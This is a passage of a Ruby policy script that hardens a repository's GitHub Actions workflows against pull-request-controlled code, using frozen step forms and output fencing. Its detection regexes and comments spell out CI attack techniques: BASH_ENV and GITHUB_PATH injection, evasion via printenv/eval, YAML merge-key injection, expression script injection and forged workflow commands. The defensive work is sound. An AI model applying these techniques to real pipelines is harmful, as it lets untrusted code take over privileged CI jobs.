# its keys are exactly these, its `with` carries exactly these inputs, and each
# input's value is fixed but `body`'s, which is free prose. No `with` value
# reaches a shell: create-pull-request takes each as data, so an expression in
# `body` is a value, never code.
REGENERATE_PR_KEYS = %w[name id if uses with].freeze
REGENERATE_PR_WITH = {
  "commit-message" => "chore(surfaces): regenerate mirrors",
  "branch" => "bot/surface-mirror-regenerate",
  "delete-branch" => "true",
  "title" => "chore(surfaces): regenerate mirrors",
  "body" => nil
}.freeze

# One shape each, and a second for pr-readiness.yml: tenkai's rendered form,
# which carries no digest step. Hatsu's own form must carry it, because its
# every step is held in READINESS_FROZEN_STEPS (zheref/hatsu#230).
# surface-mirror-check.yml carries "Canon data contracts check" after the drift step
# (zheref/hatsu#223, both steps landed: step one admitted the shape beside the
# current one and froze the step's form; step two installed the step and
# narrowed EXPECTED_STEPS to it, so one shape is admitted again). The step runs the TRUSTED nen's own validators (`direct registry`,
# `classify labels`, `classify install --dry-run`) over the pull request's data
# through the TRUSTED scripts/canon_contracts_check.sh, `NEN` the bootstrapped
# binary's absolute path and `--root "$PWD"` the PR checkout; nothing from the
# PR checkout is executed, and the guard's output is fenced between
# `::stop-commands::<token>` and the token so no line in it is a workflow
# command (hanten on #223, Feitan). The shape is anchored to the drift step by
# its name: a renamed drift step fails this file's own self-test below, never
# silently collapses the two shapes.
# surface-mirror-check.yml's "Surface-mirror drift check" step was the one unfrozen run body
# left in the guard workflows (zheref/hatsu#289 item 2, ruled 2026-10-17: freeze it). Two-step
# One step: the constant is the live body as of that ruling and the live step is held to it from this
# landing on (the self-test proves the two equal); no two-step landing was needed, since the workflow
# itself does not change (hanten on #300).
DRIFT_STEP = "Surface-mirror drift check"
DRIFT_FROZEN_GUARD = {
  "env" => {
    "NEN_BIN" => "${{ steps.nen.outputs.bin }}",
    "PINNED_REF" => "${{ steps.pin.outputs.ref }}"
  },
  "shell" => "bash",
  "run" => <<~'DRIFT_RUN'.strip
    set -uo pipefail
    # Missing trusted code is a configuration failure. Never fall back to
    # a PR-controlled guard in this privileged event context.
    guard=.trusted/scripts/surface_mirror_check.sh
    [ -f "$guard" ] || { echo "::error::trusted workflow revision has no scripts/surface_mirror_check.sh"; exit 1; }
    echo "guard script: $guard"

    # The PR checkout is the ROOT the trusted guard judges.
    #
    # `code=0; cmd || code=$?` and NOT a bare `cmd` followed by `code=$?`.
    # `shell: bash` runs `bash --noprofile --norc -e -o pipefail`, so the
    # `-e` is GitHub's and `set -uo pipefail` above does not clear it: the
    # bare form KILLED THE STEP on the guard's exit 2 before `code` was ever
    # read, and the documented skip-with-a-notice never happened — the job
    # failed every pull request, which is the outcome the header says it
    # exists to avoid. Same idiom, same reason, as the loop inside
    # scripts/surface_mirror_check.sh.
    #
    # The guards print names and links taken from the PR's tree. Between
    # `::stop-commands::<token>` and `::<token>::` the runner reads no
    # workflow command, so nothing in that output can be a forged
    # `::error`, `::add-mask` or `::set-output`; the token is fresh per run.
    # Each guard's stderr is folded into its stdout (`2>&1`): the runner
    # reads the two streams on separate readers, so a late stderr line could
    # otherwise land after the resume token. The token is printed after a
    # newline, so it starts a line even when a guard's last line lacks one.
    stop="stop_$(openssl rand -hex 16)"
    code=0
    echo "::stop-commands::${stop}"
    bash "$guard" "$PWD" 2>&1 || code=$?
    printf '\n::%s::\n' "$stop"

    case "$code" in
      0)
        echo "surfaces/ matches a fresh generation."
        ;;
      2)
        # Unreachable at a pin that carries the verb, and kept as a FAILURE
        # rather than deleted. Through v0.4.0 this branch was a loud skip,
        # because the pinned nen predated `nen surface`. From v0.5.0 onward the
        # verb is in the pinned binary, so this exit means the pin or the
        # bootstrap is wrong — a thing to report, never to pass through.
        echo "::error title=surface-mirror-check could not run::The bootstrapped nen (${PINNED_REF}) has no 'surface mirror' verb, so surfaces/codex and surfaces/cursor were NOT checked. At this pin that is a defect in the pin or the bootstrap, not a condition to skip past: nen/contract.json's dependency.pinned_ref is expected to name a nen carrying the verb. See docs/SURFACES.md § 4."
        exit 1
        ;;
      3)
        echo "::error::no nen binary reached the check step — the bootstrap above should have made this impossible."
        exit 1
        ;;
      *)
        echo "::error::surfaces/ has drifted from claude/skills + claude/agents. Regenerate with 'nen surface mirror generate' (both surfaces) and commit the result — see the guard output above and docs/SURFACES.md § 3."
        exit "$code"
        ;;
    esac

    # CORRECTNESS, NOT ONLY DRIFT (zheref/hatsu#72). The drift check above
    # proves surfaces/ matches a fresh generation; a generator bug that is
    # reproduced faithfully on every regeneration passes it forever. The
    # link guard resolves every relative link in the generated markdown
    # from its own file's directory and fails on one that dangles. Same
    # trust shape: the guard is the trusted revision's, the PR checkout is
    # only the root it judges. It needs no nen, so it never exits 3. It is
    # reached only when the drift verdict above is 0: a drift-red run says
    # nothing about links, and the PR sees the link verdict once it regenerates.
    link_guard=.trusted/scripts/surface_link_check.sh
    [ -f "$link_guard" ] || { echo "::error::trusted workflow revision has no scripts/surface_link_check.sh"; exit 1; }
    link=0
    echo "::stop-commands::${stop}"
    bash "$link_guard" "$PWD" 2>&1 || link=$?
    printf '\n::%s::\n' "$stop"
    case "$link" in
      0)
        echo "every relative link under surfaces/ resolves."
        ;;
      1)
        echo "::error::a relative link under surfaces/ dangles (file, link and resolved path are listed above). Fix the authored source or the generator, regenerate, and commit — never an allowlist. See scripts/surface_link_check.sh."
        exit 1
        ;;
      *)
        echo "::error::the surface link guard could not run (exit $link). Exit 2 is a wiring defect: the root is not a Hatsu checkout, surfaces/ is empty, a file is unreadable, or a file name carries a control character. Any other exit is unexpected. See the guard output above."
        exit 1
        ;;
    esac
  DRIFT_RUN
}.freeze
# Step one of zheref/hatsu#597 admits the updated exit-1 and exit-2 annotations
# beside DRIFT_FROZEN_GUARD before .github/workflows/surface-mirror-check.yml
# installs them. Exit 1 now covers source concrete-marker refusals alongside
# drift (with the placeholder remedy), and exit 2 names unreadable mirrored
# sources alongside a missing verb or nen refusal.
DRIFT_FROZEN_GUARD_NEXT = DRIFT_FROZEN_GUARD.merge(
  "run" => DRIFT_FROZEN_GUARD.fetch("run")
    .sub(
      <<~'OLD_TWO'.strip.gsub(/^/, "  "),
        2)
          # Unreachable at a pin that carries the verb, and kept as a FAILURE
          # rather than deleted. Through v0.4.0 this branch was a loud skip,
          # because the pinned nen predated `nen surface`. From v0.5.0 onward the
          # verb is in the pinned binary, so this exit means the pin or the
          # bootstrap is wrong — a thing to report, never to pass through.
          echo "::error title=surface-mirror-check could not run::The bootstrapped nen (${PINNED_REF}) has no 'surface mirror' verb, so surfaces/codex and surfaces/cursor were NOT checked. At this pin that is a defect in the pin or the bootstrap, not a condition to skip past: nen/contract.json's dependency.pinned_ref is expected to name a nen carrying the verb. See docs/SURFACES.md § 4."
          exit 1
          ;;
      OLD_TWO
      <<~'NEW_TWO'.strip.gsub(/^/, "  ")
        2)
          # Exit 2 is a mirrored source the scan could not read (a wiring
          # defect, zheref/hatsu#531), a pinned nen without the 'surface mirror'
          # verb, or a refusal from nen itself — never a condition to skip past.
          echo "::error title=surface-mirror-check could not run::surface_mirror_check.sh could not complete (exit 2): either a mirrored source could not be read (wiring defect), the bootstrapped nen (${PINNED_REF}) lacks 'surface mirror' (pin/bootstrap defect), or nen refused the invocation, so surfaces/codex, surfaces/cursor and surfaces/antigravity were NOT checked. See the guard output above and docs/SURFACES.md § 4."
          exit 1
          ;;
      NEW_TWO
    )
    .sub(
      <<~'OLD_OTHER'.strip.gsub(/^/, "  "),
        *)
          echo "::error::surfaces/ has drifted from claude/skills + claude/agents. Regenerate with 'nen surface mirror generate' (both surfaces) and commit the result — see the guard output above and docs/SURFACES.md § 3."
          exit "$code"
          ;;
      OLD_OTHER
      <<~'NEW_OTHER'.strip.gsub(/^/, "  ")
        *)
          echo "::error::surface_mirror_check.sh failed (exit ${code}): either a mirrored source carries a concrete generated marker (source refusal — describe the marker only with a placeholder such as '(surface: <s>)' in claude/ or hooks/, because regenerating is also refused there) or surfaces/ has drifted from claude/skills + claude/agents (regenerate all three surfaces — see scripts/surface_mirror_regenerate.sh and commit). See the guard output above and docs/SURFACES.md § 3."
          exit "$code"
          ;;
      NEW_OTHER
    )
).freeze
raise "workflow-runner-policy: DRIFT_FROZEN_GUARD_NEXT did not rewrite DRIFT_FROZEN_GUARD" if DRIFT_FROZEN_GUARD_NEXT == DRIFT_FROZEN_GUARD
CANON_CONTRACTS_STEP = "Canon data contracts check"
CANON_CONTRACTS_AFTER = "Surface-mirror drift check"
CANON_CONTRACTS_FROZEN = {
  "env" => {
    "NEN_BIN" => "${{ steps.nen.outputs.bin }}"
  },
  "shell" => "bash",
  "run" => <<~'RUN'.strip
    set -uo pipefail
    guard=.trusted/scripts/canon_contracts_check.sh
    [ -f "$guard" ] || { echo "::error::trusted workflow revision has no scripts/canon_contracts_check.sh"; exit 1; }
    [ -f "$NEN_BIN" ] || { echo "::error::no bootstrapped nen binary at '${NEN_BIN}'."; exit 1; }
    stop="stop_$(openssl rand -hex 16)" || stop=""
    [[ "$stop" =~ ^stop_[0-9a-f]{32}$ ]] || { echo "::error::could not draw a fresh token to fence the guard's output; nothing was checked."; exit 1; }
    code=0
    echo "::stop-commands::${stop}"
    NEN="$NEN_BIN" bash "$guard" --root "$PWD" 2>&1 || code=$?
    printf '\n::%s::\n' "$stop"
    case "$code" in
      0) echo "the canon data contracts hold every stated invariant." ;;
      1) echo "::error::a canon data contract breaks an invariant nen states (contracts/direct.registry.json, contracts/classify.taxonomy.json or nen/labels.json) — see the guard output above."; exit 1 ;;
      *) echo "::error::canon_contracts_check could not run (exit ${code}) — see the guard output above."; exit 1 ;;
    esac
  RUN
}.freeze
DIRECT_MATRIX_STEP = "Direct matrix drift check"
DIRECT_MATRIX_FROZEN = {
  "shell" => "bash",
  "run" => <<~'RUN'.strip
    set -euo pipefail
    node .trusted/scripts/direct_matrix_ci_check.mts "$PWD"
  RUN
}.freeze
# The redaction-guard fixture in CI (zheref/hatsu#337, both steps landed):
# surface-mirror-check.yml carries "Redaction guard fixture" right before its finish
# step, and the step is held to this one form. It runs the TRUSTED
# scripts/private_name_check_fixture.sh, which exercises the TRUSTED
# scripts/private_name_check.sh beside it over invented names, a stub gh and scratch
# trees under mktemp: no secret, no private list, no nen. The fixture reads, executes and
# prints nothing from the pull request's checkout (every path is its own or mktemp's), so
# its output needs no fence -- a property the fixture holds on the trusted revision, not one
# this form enforces (Feitan, SEC-7). The
# fixture's own exit is the verdict, propagated by errexit with nothing mapped, so the
# body is no shell verdict of its own (BC-11). Step one admitted the step-less shape
# beside it; step two added the step to EXPECTED_STEPS and dropped that admission, so
# the default one-shape row applies and its absence is refused. What it proves is the
# guard on the trusted revision (the base's copy), on the runner's Linux toolchain: a pull
# request that breaks the guard is judged by that copy, so its red lands on the pull
# requests after it merges, the fix included.
REDACTION_FIXTURE_STEP = "Redaction guard fixture"
REDACTION_FIXTURE_FROZEN = {
  "shell" => "bash",
  "run" => <<~'RUN'.strip
    set -euo pipefail
    bash .trusted/scripts/private_name_check_fixture.sh
  RUN
}.freeze
# HA#381 preparer: admit the pinned runtime before a later PR activates the
# typed API reader. The current trusted base rejects any added step, so the
# live workflow keeps its existing API implementation in this preparer.
PLUGIN_BUMP_NODE_STEP = "Set up Node for plugin bump API reads"
PLUGIN_BUMP_NODE_FROZEN = CANON_LINT_FROZEN_NODE.freeze
PLUGIN_BUMP_API_STEP = "Compute changed files + base .claude-plugin/plugin.json (API — no git credential)"
PLUGIN_BUMP_STEPS = EXPECTED_STEPS.fetch("plugin-bump-check.yml").dup.insert(-2, TRAILER_GUARD_STEP).freeze
PLUGIN_BUMP_NODE_STEPS = PLUGIN_BUMP_STEPS.dup.insert(PLUGIN_BUMP_STEPS.index(PLUGIN_BUMP_API_STEP), PLUGIN_BUMP_NODE_STEP).freeze
# Canon's new route verifies the downloaded script before bash sees it.
# It has no consumer fallback; both the ref and script digest are trusted.
CANON_LINT_NEN_PIN = READINESS_FROZEN_PIN.merge(
  "run" => READINESS_FROZEN_PIN.fetch("run").sub(
    'echo "ref=$ref" >> "$GITHUB_OUTPUT"',
    <<~'RUN'.strip
      script_sha="$(jq -j '.dependency.bootstrap.scriptSha256 // empty' .trusted/nen/contract.json 2>/dev/null && printf .)" || script_sha=""
      script_sha="${script_sha%.}"
      [[ "$script_sha" =~ ^[0-9a-f]{64}$ ]] || { echo "::error::trusted bootstrap script digest must be 64 lowercase hex digits."; exit 1; }
      echo "script_sha=$script_sha" >> "$GITHUB_OUTPUT"
      echo "ref=$ref" >> "$GITHUB_OUTPUT"
    RUN
  )
).freeze
CANON_LINT_NEN_BOOTSTRAP = NEN_BOOTSTRAP_NEXT.merge(
  "env" => NEN_BOOTSTRAP_NEXT.fetch("env").merge("SCRIPT_SHA256" => "${{ steps.pin.outputs.script_sha }}"),
  "run" => NEN_BOOTSTRAP_NEXT.fetch("run").sub(
    'bin="$(bash "${RUNNER_TEMP}/nen-bootstrap.sh" --ref "$ref")"',
    <<~'RUN'.strip
      [[ "$SCRIPT_SHA256" =~ ^[0-9a-f]{64}$ ]] || { echo "::error::trusted bootstrap script digest must be 64 lowercase hex digits."; exit 1; }
      printf '%s  %s\n' "$SCRIPT_SHA256" "${RUNNER_TEMP}/nen-bootstrap.sh" | sha256sum -c -
      bin="$(bash "${RUNNER_TEMP}/nen-bootstrap.sh" --ref "$ref")"
    RUN
  )
).freeze
# Exact next job shape: no Node action, and no combination of old and new
# steps. Canon adds script verification to readiness's frozen pin/bootstrap;
# the independent binary digest step remains readiness's exact form.
CANON_LINT_NEN_FROZEN_STEPS = {
  "Checkout PR head (data only — nothing from here is executed)" => READINESS_FROZEN_HEAD_CHECKOUT,
  "Checkout guard code from the trusted workflow revision" => READINESS_FROZEN_TRUSTED_CHECKOUT,
  "Enforce workflow runner policy from trusted workflow revision" => READINESS_FROZEN_POLICY,
  "Read the pinned nen ref from trusted nen/contract.json" => CANON_LINT_NEN_PIN,
  "Bootstrap nen at the trusted pinned ref (checksum-verified, two steps, never a pipe)" => CANON_LINT_NEN_BOOTSTRAP,
  NEN_DIGEST_STEP => NEN_DIGEST_FROZEN,
  CANON_LINT_STEP => CANON_LINT_NEN_GUARD
}.freeze
CANON_LINT_NEN_STEPS = [EXPECTED_STEPS.fetch(CANON_LINT_WORKFLOW).first,
                        *CANON_LINT_NEN_FROZEN_STEPS.keys,
                        EXPECTED_STEPS.fetch(CANON_LINT_WORKFLOW).last].freeze
ALLOWED_STEP_SHAPES = EXPECTED_STEPS.transform_values { |steps| [steps] }.merge(
  CANON_LINT_WORKFLOW => [EXPECTED_STEPS.fetch(CANON_LINT_WORKFLOW), CANON_LINT_NEN_STEPS],
  "plugin-bump-check.yml" => [PLUGIN_BUMP_STEPS, PLUGIN_BUMP_NODE_STEPS],
  "pr-readiness.yml" => [EXPECTED_STEPS.fetch("pr-readiness.yml"), EXPECTED_STEPS.fetch("pr-readiness.yml") - [NEN_DIGEST_STEP]]
  # surface-mirror-check.yml: one shape again (the default row). zheref/hatsu#337's
  # two-step landing is complete, so the redaction fixture step's absence is refused.
).freeze

# surface-mirror-regenerate.yml's own trigger shape. `nil` marks an event that
# carries no further keys at all (`workflow_dispatch: {}` — a bare mapping
# with nothing inside it, not `types:`); every other event names its expected
# sub-keys and their exact values.
BUILDER_TRIGGERS = {
  "surface-mirror-regenerate.yml" => {
    "workflow_dispatch" => nil,
    "push" => { "branches" => %w[main], "paths" => REGENERATE_PATHS }
  }
}.freeze

# The exact workflow-level `permissions:` this builder needs and no more:
# `contents: write` to push its branch, `pull-requests: write` to open the PR.
# Nothing here ever touches `checks:` — that is the PR-targeting workflows'
# concern, not a push-to-main builder's.
BUILDER_PERMISSIONS = {
  "surface-mirror-regenerate.yml" => { "contents" => "write", "pull-requests" => "write" }
}.freeze

# EVERY PER-WORKFLOW TABLE COVERS EXACTLY THE WORKFLOWS IT SHOULD (Chrollo,
# hanten on #135). A registration that misses one table -- a workflow in
# neither cancel-in-progress list nor readiness concurrency policy, which
# validate_concurrency would accept in silence -- stops this script at load,
# before it judges anything.
PR_WORKFLOWS = (PORTABLE_HOSTED_WORKFLOWS + PENDING_HOSTED_WORKFLOWS).freeze
{
  "EXPECTED_JOBS" => [EXPECTED_JOBS.keys, PRIVILEGED_WORKFLOWS],
  "EXPECTED_STEPS" => [EXPECTED_STEPS.keys, PRIVILEGED_WORKFLOWS],
  "ALLOWED_JOB_GUARDS" => [ALLOWED_JOB_GUARDS.keys, PR_WORKFLOWS],
  "BASE_TYPES" => [BASE_TYPES.keys, PR_WORKFLOWS],
  "HARDENED_TYPES" => [HARDENED_TYPES.keys, PR_WORKFLOWS],
  "CHECK_CREATION" => [CHECK_CREATION.keys, PR_WORKFLOWS],
  "BUILDER_TRIGGERS" => [BUILDER_TRIGGERS.keys, BUILDER_WORKFLOWS],
  "BUILDER_PERMISSIONS" => [BUILDER_PERMISSIONS.keys, BUILDER_WORKFLOWS],
  "RELEASE_WORKFLOW_SHA256" => [RELEASE_WORKFLOW_SHA256.keys, RELEASE_WORKFLOWS],
  "concurrency policies" => [CANCEL_IN_PROGRESS_REQUIRED + CANCEL_IN_PROGRESS_FORBIDDEN + ["pr-readiness.yml"], PRIVILEGED_WORKFLOWS]
}.each do |table, (have, want)|
  next if have.sort == want.sort
  abort "workflow-runner-policy: #{table} covers #{have.sort.join(", ")}, not #{want.sort.join(", ")}: a workflow's registration is incomplete"
end

# Workflows that read a dependency pin and then fetch+execute a bootstrap from a
# URL built out of it. The pin MUST come from the trusted workflow checkout: a PR
# that can edit the pin can choose the binary that judges it. Keyed by the step's
# declared NAME, not its index -- an index silently pointed at the wrong step when
# pr-readiness.yml (no exec-bit step) shifted everything up by one.
TRUSTED_PIN_STEP = "Read the pinned nen ref from trusted nen/contract.json"
# Steps whose `run` must carry an exact argument. Same reason: nen 0.10.0 falls
# back to <cwd>/nen/gates.json when --gates is absent, and the cwd in these jobs
# is the PR HEAD checkout -- so a dropped flag hands the PR the gate that judges
# it, and reads like a harmless simplification.
# An argument is required ON THE INVOCATION, not merely present in the step. A
# substring test is satisfied by `echo --gates "$PWD/.trusted/nen/gates.json"`
# while the real call omits the flag and nen falls back to <cwd>/nen/gates.json --
# the PR's own copy. So each entry names the command that must carry it.
REQUIRED_STEP_ARGS = {
  "pr-readiness.yml" => {
    "Readiness verdict" => { invocation: "pr ready", argument: '--gates "$PWD/.trusted/nen/gates.json"' }
  }
}.freeze

# A `run:` scalar with its COMMENT LINES REMOVED. Every assertion below matches
# against this, never the raw scalar. `include?` on the raw text proves only that
# a string appears SOMEWHERE -- a PR can satisfy it from a comment or an unrelated
# `echo` while the executable line reads the PR's own copy, which is precisely the
# bypass these guards exist to stop. This repository's own workflow headers quote
# these paths in prose, so the bypass vector is present by construction, not
# hypothetical.
# Is the occurrence at `index` inside a DIAGNOSTIC command -- an `echo`/`printf`
# that merely names the file -- rather than a command that opens it?
#
# SCOPED TO THE COMMAND SEGMENT, not to the whole line, and that distinction is
# the finding this answers. Testing "does echo appear anywhere before the match"
# exempts `echo ok; cat nen/gates.json`, where the second command really does
# read the PR-controlled file. So the line is split on shell command separators
# and only the segment containing the occurrence is considered.
# Every construct that can RUN a command. `$(...)` and backticks are command
# substitution; `<(...)` and `>(...)` are process substitution, which runs its
# body in a subshell and is easy to miss because it contains no `$`.
# Every construct through which a "diagnostic" can actually touch a file.
# `$(...)` and backticks are command substitution; `<(...)`/`>(...)` are process
# substitution. PLAIN REDIRECTION belongs here too and was missed: `echo <
# nen/gates.json` runs no sub-command and still makes the shell open the
# PR-controlled file, and `<<<` is the same in here-string form. `>` is included
# for the mirror case -- a "diagnostic" that writes to a taxonomy path is not a
# diagnostic either.
EXECUTING_CONSTRUCTS = ["$(", "`", "<(", ">(", "<", ">"].freeze

def diagnostic_at?(line, index)
  start = 0
  # `&&` is listed before the single-character class so it wins at the same
  # position; a BARE `&` is a separator in its own right -- `echo ok & cat
  # nen/gates.json` runs `cat` -- and omitting it left the whole line reading as
  # one `echo` segment.
  line.scan(/\|\||&&|[;|&]/) do
    match = Regexp.last_match
    break if match.begin(0) > index
    start = match.end(0)
  end
  # Leading `{`, `(` and whitespace are grouping, not the command word.
  segment = line[start...index].to_s.sub(/\A[\s({]+/, "")
  # NO FORM OF SHELL EXECUTION IS A DIAGNOSTIC, even inside `echo`. The command
  # word alone is not enough: `echo "ref=$(jq -r .dependency.pinned_ref
  # nen/contract.json)"` begins with `echo`, but the substitution performs a real
  # read and emits its value -- and `echo > >(cat nen/gates.json)` does the same
  # through a PROCESS substitution, which carries neither `$(` nor a backtick.
  # Enumerated as one list rather than patched per form, because this has now
  # been wrong twice and the next form would have been a third fix.
  return false if EXECUTING_CONSTRUCTS.any? { |form| segment.include?(form) }
  !(segment =~ /\A(echo|printf)\b/).nil?
end

def code_of(run)
  return "" unless run
  run.lines.reject { |line| line.strip.start_with?("#") }.join
end

# The PR-root script spellings refused on a workflow's code lines (zheref/hatsu#289 item 2). ANYWHERE is
# the original guard, kept whole; AT_COMMAND adds the command-position spellings the self-test names.
PR_ROOT_SCRIPT_ANYWHERE = /(?:bash|ruby|source)\s+["']?(?:\.\/)?scripts\//
PR_ROOT_SCRIPT_AT_COMMAND = /(?:^|[;&|({]\s*|\b(?:then|do|else)\s+)(?:(?:sh|bash(?:\s+-[a-zA-Z]+)*|ruby|source|sudo|command|exec|eval|time|timeout\s+\S+|env(?:\s+\w+=\S*)*|\.)\s+)?["']?(?:\.\/|"?\$\{?PWD\}?"?\/)?scripts\/\S/
# Taxonomy files that decide how a privileged job behaves: the dependency pin
# selects the BINARY, the gates file selects REVIEWER IDENTITIES, and workflow
# configuration supplies FORBIDDEN TRAILER KEYS. In a
# pull_request_target job the cwd is the PR HEAD checkout, so an unprefixed read
# is the PR's own copy -- a PR choosing the binary, or the gate, that judges it.
TRUSTED_ONLY_DATA = %w[nen/contract.json nen/gates.json nen/workflow.json].freeze

# Refs that denote a revision the pull request cannot control. `github.sha` is
# trusted on `pull_request_target` (last commit on the default branch). On
# `pull_request` and `pull_request_review` it can point to PR-controlled code.
# The exact event base is trusted on every admitted event.
BASE_SHA_REF = "${{ github.event.pull_request.base.sha }}".freeze
GITHUB_SHA_REF = "${{ github.sha }}".freeze

# `github.sha` is trusted ONLY when the workflow subscribes to nothing but
# `pull_request_target`, where it is the last commit on the default branch. The
# moment a review event is added it becomes the last MERGE COMMIT ON THE PR
# BRANCH, and checking that out loads PR-controlled content into a job holding a
# credential. So the admissible trusted refs depend on the trigger set, and this
# is conditional rather than a list.
def trusted_refs_for(events)
  events == ["pull_request_target"] ? [BASE_SHA_REF, GITHUB_SHA_REF] : [BASE_SHA_REF]
end

# The ONLY spellings that denote the trusted checkout: `.trusted/` at the start of
# the token, optionally rooted at $PWD, optionally opened by a quote. Anything
# else -- a sibling `attacker.trusted/`, a traversal `../.trusted/` -- is refused.
TRUSTED_PREFIX = %r{\A["']?(?:\$PWD/|\$\{PWD\}/)?\.trusted/\z}.freeze

# Messages carry PR-controlled text (workflow file names, step names) and are
# printed in the trusted policy step, outside any `::stop-commands::` window.
# A file named `x\n::warning title=forged::y.yml` would otherwise start a log
# line with a workflow command (hanten on step two, Feitan SEC-7), so every
# control character is printed escaped, never raw.
def fail_policy(message)
  safe = message.to_s.gsub(/[\x00-\x1f\x7f]/) { |c| format("\\x%02x", c.ord) }
  warn "workflow-runner-policy: #{safe}"
  raise SystemExit, 1
end

def mapping(node, context)
  fail_policy("#{context} must be a mapping") unless node.is_a?(Psych::Nodes::Mapping)
  result = {}
  node.children.each_slice(2) do |key, value|
    fail_policy("#{context} repeats key #{key.value.inspect}") if result.key?(key.value)
    result[key.value] = value
  end
  result
end

# A merge key (`<<:`) or an alias (`*name`) makes a mapping's keys or a value
# something other than what the node in front of this validator says: `<<:
# {GH_HOST: attacker.invalid}` adds an env var no key spells, and an alias node
# carries no value at all. No workflow here uses either, so both are refused by
# name rather than crashing the readers below (hanten, Nobunaga N24).
def reject_duplicate_keys(node, context = "workflow")
  case node
  when Psych::Nodes::Mapping
    seen = {}
    node.children.each_slice(2) do |key, value|
      fail_policy("#{context} carries a non-scalar mapping key") unless key.is_a?(Psych::Nodes::Scalar)
      fail_policy("#{context} uses a YAML merge key (<<:), which this policy does not admit") if key.value == "<<"
      fail_policy("#{context} repeats key #{key.value.inspect}") if seen[key.value]
      seen[key.value] = true
      reject_duplicate_keys(value, "#{context}.#{key.value}")
    end
  when Psych::Nodes::Sequence
    node.children.each_with_index { |child, index| reject_duplicate_keys(child, "#{context}[#{index}]") }
  when Psych::Nodes::Alias
    fail_policy("#{context} uses a YAML alias (*#{node.anchor}), which this policy does not admit")
  end
end

def scalar(node)
  return nil if node.nil?
  fail_policy("expected a plain value, found a YAML #{node.class.name.split("::").last.downcase}") unless node.is_a?(Psych::Nodes::Scalar)
  node.value
end

# A step with exactly ONE legitimate form: the keys are name plus the frozen
# hash's own, and every value is equal byte for byte -- the run compared WHOLE,
# comment lines included, never through code_of.
def require_frozen_step(step, frozen, label)
  fail_policy("#{label} is missing") unless step
  # A two-step landing admits a LIST of forms, each exact: the first that holds passes with nothing
  # printed; when every form fails, the last form's refusal is replayed and the step is refused; an
  # empty list is a wiring fault, named (zheref/hatsu#289 item 3).
  if frozen.is_a?(Array)
    fail_policy("#{label} admits no form (an empty list)") if frozen.empty?
    captured = ""
    frozen.each do |form|
      buffer = StringIO.new
      real_stderr = $stderr
      begin
        $stderr = buffer
        require_frozen_step(step, form, label)
        return
      rescue SystemExit => error
        raise unless error.status == 1
        captured = buffer.string
      ensure
        $stderr = real_stderr
      end
    end
    $stderr.write(captured)
    raise SystemExit, 1
  end
  allowed = (["name"] + frozen.keys).sort
  fail_policy("#{label} may carry only #{allowed.join(", ")}") unless step.keys.sort == allowed
  frozen.each do |key, value|
    if value.is_a?(Hash)
      # `env` and a checkout's `with`: an exact mapping, every key and every
      # value, so an added RUBYOPT/PATH/BASH_ENV or a moved ref is a byte
      # inequality like any other. A Regexp value is one of tenkai's render-time
      # placeholders (READINESS_RENDERED_STEPS): the key is still exact, and
      # the value must match the pattern whole.
      actual = mapping(step[key], "#{label} #{key}").transform_values { |node| scalar(node) }
      fail_policy("#{label} #{key} must carry exactly #{value.keys.join(", ")}") unless actual.keys.sort == value.keys.sort
      value.each do |name, want|
        ok = want.is_a?(Regexp) ? actual[name].is_a?(String) && want.match?(actual[name]) : actual[name] == want
        fail_policy("#{label} #{key} #{name} must be exactly the frozen form") unless ok
      end
      next
    end
    actual = if key == "run"
               scalar(step["run"]).to_s.strip
             else
               scalar(step[key])
             end
    fail_policy("#{label} #{key} must be exactly the frozen form") unless actual == value
  end
end

# The YAML text of a frozen step, as the self-test writes it and step 2 copies
# it: `name`, then the frozen keys in their own order, the run as a `|` block.
def render_step(name, frozen)
  text = +"      - name: #{name}\n"
  frozen.each do |key, value|
    case key
    when "env", "with" then text << "        #{key}:\n" << value.map { |var, val| "          #{var}: #{val}\n" }.join
    when "run" then text << "        run: |\n" << value.lines.map { |line| "          #{line.chomp}\n" }.join
    else text << "        #{key}: #{value}\n"
    end
  end
  text
end

# A TRIPWIRE, NOT THE BOUNDARY. A line appended to $GITHUB_ENV becomes every
# later step's environment (`BASH_ENV=./x.sh` makes bash source a PR-checkout
# file before even a frozen body), and a line appended to $GITHUB_PATH puts a
# PR directory ahead of `nen`, `gh` and `openssl`. No workflow here needs
# either, so a LITERAL mention in a run -- comment lines included, since a text
# check cannot tell a write from a quote -- is refused, with the runner's
# file-command directory and `${!` indirection. THAT IS ALL IT CATCHES: a name
# assembled at run time (`printenv | sed -n 's/^GITHUB_E.V=//p'`, `eval` over
# `"$GITHUB_E""NV"`, a glob over `$RUNNER_TEMP/_runner_file_comm*`) passes it
# (hanten on step two: Feitan, Nobunaga, Phinks). The control that closes those
# is structural: in pr-readiness.yml every step is frozen (READINESS_FROZEN_
# STEPS), so no step can carry such a line at all; in the other workflows the
# step keys, `uses:`, `shell:` and env keys are held to exact allowlists below.
# A step-level `BASH_ENV` or `ENV` is refused here within its own step.
ENV_FILE_COMMANDS = /GITHUB_ENV|GITHUB_PATH|_runner_file_commands|\$\{!/.freeze
def refuse_env_writes(path, step)
  name = scalar(step["name"]).inspect
  if scalar(step["run"]).to_s.match?(ENV_FILE_COMMANDS)
    fail_policy("#{path} step #{name} touches $GITHUB_ENV, $GITHUB_PATH or an indirect expansion; " \
                "a later step, frozen or not, would inherit what it writes (BASH_ENV, PATH)")
  end
  return unless step["env"]
  keys = mapping(step["env"], "#{path} step #{name} env").keys
  bad = keys & %w[BASH_ENV ENV]
  fail_policy("#{path} step #{name} sets #{bad.join(", ")}, which makes bash source a file first") unless bad.empty?
end

# AN EXPRESSION IN A RUN IS SHELL SOURCE (zheref/hatsu#190). Actions substitutes
# every `${{ }}` in a `run:` before bash parses it -- in a bash comment line
# too -- so `${{ github.event.head_commit.message }}` there is script
# injection: a quote or a newline in the message becomes code. A value reaches
# a run through the step's `env:`, which no quoting can escape, and no
# workflow here writes an expression into a run, so ANY `${{` in one is
# refused: `github.event.*`, and `github.head_ref`, `inputs.*` and step
# outputs with it, in every workflow, the frozen ones included.
def refuse_run_expressions(path, step)
  return unless scalar(step["run"]).to_s.include?("${{")
  fail_policy("#{path} step #{scalar(step["name"]).inspect} writes a ${{ }} expression into its run, which " \
              "Actions substitutes into the shell source before bash parses it; pass the value through env")
end

# THE EXACT-HEAD CHECK RUN, FROZEN AT BOTH ENDS (Phinks QA-18, hanten on #135).
# A `:start` workflow creates its check in_progress and finishes it with the
# job's status mapped: success, cancelled, and failure for anything else. The
# pattern checks let `*) conclusion=failure` become success, a check be created
# already completed and green, and `cancelled` map to success, each through
# --self-test, so both steps are held in one form; the check's name is the one
